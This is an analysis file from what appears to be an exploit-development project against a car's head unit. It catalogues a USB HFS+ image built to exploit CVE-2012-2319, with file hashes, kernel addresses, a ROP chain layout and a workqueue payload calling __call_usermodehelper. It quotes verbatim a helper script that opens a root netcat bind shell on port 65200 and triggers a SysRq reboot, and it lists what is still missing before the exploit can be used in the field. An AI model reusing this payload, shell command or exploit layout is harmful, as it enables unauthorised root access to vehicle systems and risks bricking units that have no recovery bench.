# Tony HFS+ USB v19 package - 2026-12-29

Received on 2026-12-30 from the 08 field-car side / Tony on Reddit; private
research material, not for public redistribution. Source: user-supplied
attachments saved in the chat (original names kept). The package is one
working-build snapshot; it is not part of the 213-file v1-v9 bundle already
described in `references/other-owner-answers-2026-12-29/`.

## Files

| File | Bytes | SHA-256 |
| --- | ---: | --- |
| `build_workqueue_v19_probe.py` | 8,871 | `3cfdfce2a1b8afa3234c41a2017e7d8a667935c0a8e976272028f411182bd879` |
| `README.md` (original, kept verbatim) | 3,835 | `84836917f1a784fdafa4817c2c17170aa240c684a0bd641a76da32507c6fef79` |
| `ANALYSIS.md` (this file) | - | - |
| `usb_hfsplus_cve2012_2319_probe_workqueue_v19_directfw_nc65200_newuuid_2026-12-29.usb.img` | 9,437,184 | `b6410350ef69c284d840137b8ace857594664aff233aef0a8131580a26d95e3a` |

The README was written by the 08 side in Spanish; the builder is a portable
copy whose only changes are `base/` and `out/` path resolution. The package
does not contain the two base images, the raw output image, the metadata
JSON, the monitor or the USB writer described in the README.

## What the USB image contains

Verified locally on 2026-12-30 without writing to a car or USB stick:

- 9,437,184 bytes, MBR signature `55 AA`; partition 1 type `0xAF`, start LBA
  2048, 16,384 sectors. The raw HFS+ image sits at USB offset `0x100000`.
- Raw HFS+ image SHA-256
  `67d8c0e7402a011639bb79cdb88f1fc18d9bffdf6043f94b95bb3c4482243fde`
  (8,388,608 bytes), exactly the raw hash printed in the v19 README.
- HFS+ volume header signature at 0x400 is `H+`; volume label is the new
  UTF-16BE `EN1X0009` (2 occurrences); finder info `e73a9c5b12f04d86`.
- Workqueue payload at raw offset `0xC30B2` (E) / `0xC30D2` (T): the 256-byte
  blob at `E+0x120` has `work.data=0x300`, entry list self-pointers at
  `M+4`, `func=0x8005A86C` (`__call_usermodehelper`), completion at
  `M+240`, `path="/bin/sh"`, `argv=["/bin/sh","-c",<script>]`, `envp=[]`,
  `wait=0` (`UMH_WAIT_EXEC`). M = `0x8056E574`. The 22-word stage-2 ROP
  chain is identical to the builder's `stage2()` constants and starts with
  the copy gadget `0x80067D34`; schedule_work `0x8005C470`, msleep
  `0x80052C34`, spin `0x8000EB5C`.
- The helper script embedded in the image is byte-identical to the builder:
  `/sbin/iptables-restore < /opt/system/etc/fw/fw-debug-mode-v4;/usr/bin/timeout -t 120 /usr/bin/nc -ll -p65200 -e/bin/sh;[ -e /tmp/x ]||echo b>/proc/sysrq-trigger`
  (160 characters).
- The builder's hash asserts for its inputs (raw `6c4d99dd...efb9`, USB
  `6178b241...18b7`), the raw/USB separation and length, and the stage-2
  constants all match this observed layout, but the builder was not run
  here because the base pair is absent.

This is a build-level check. No payload was executed, no QEMU test was run
against this image, and nothing was written to a stick or to the 26/08 car.

## Status and limits

- **Offline build only.** The README says v19 was generated 2026-12-29 and
  the metadata says `offline build only; not written to USB yet`. No USB
  write log, no field monitor, no `root_proof_v19` and no field result.
- **No working shell exists in the record.** v17/v18 monitors ended
  `success=false`, `root_proof_time=null`; v8/v9 gave no connection. The
  v19 helper includes a root listener `nc -ll -p65200 -e /bin/sh`, and a
  120 s SysRq reboot marker if `/tmp/x` is absent. The marker proves only
  helper execution, not shell success, and a stick left in across reboot
  can re-trigger/loop.
- **v19 is not in the 213-file manifest.** It is separate working material
  for the owner; its README says so explicitly.

## What is still missing before a build or field use

1. The two base images the builder hashes: raw
   `hfsplus_cve2012_2319_rop_nc_shell_compact.img` (`6c4d99dd...efb9`) and
   USB `usb_hfsplus_cve2012_2319_rop_nc_shell_compact.img` (`6178b241...18b7`).
2. The v19 build metadata JSON (`87c2c314a010aa3de4a9dd95b36304929e72d20d9770a99dea94b2b8e12fa58c`)
   and the raw v19 image (`67d8c0e7...`) if a full set is wanted.
3. The v19 monitor `v19_nc_monitor.py` and USB writer
   `write_usb_v19_clear_raw.ps1`; only the README names them.
4. Field firewall/port confirmation for the target car (v19 uses 65200
   inbound after loading the debug firewall directly). The 26 field
   firewall and interface binding have not been measured for this path; the
   08 debug firewall file was verified statically for TCP 65200 on eth0 and
   usbDLink0.
5. For the 26 car: 26 kernel symbols/addresses and the 26-specific chain.
   All v19 addresses are fixed 130.008.003 addresses (`0x8056E574` add-on
   data blob, 22-word ROP, helper/schedule/msleep gadgets). Reusing them on
   130.026.001 is forbidden by the project rules and would be unsafe.
6. Any recovery/bench plan. 08 and 26 have no restorable bench.

The 26 fingerprint file is `extract/afs_root/1410191851/app_fs/system/etc/fw/fw-debug-mode-v4`;
the static check confirms `debug-input-hsfz` and `debug-input-debug` accept
TCP 65200 on eth0/usbDLink0, and the helper would load that file in image.

## Relation to the earlier pending bundle

The 213-file v1-v9 bundle still has no transferred bytes; this v19 package
delivers one builder and one USB image only. It does not close the base
pair, v1-v9 scripts, 08 `vmlinux.elf`, ROP report, corrected 72-ID answers
or the full field logs. It also raises the same v10/v11 manifest anomaly:
v19 is a later build not described in that manifest.
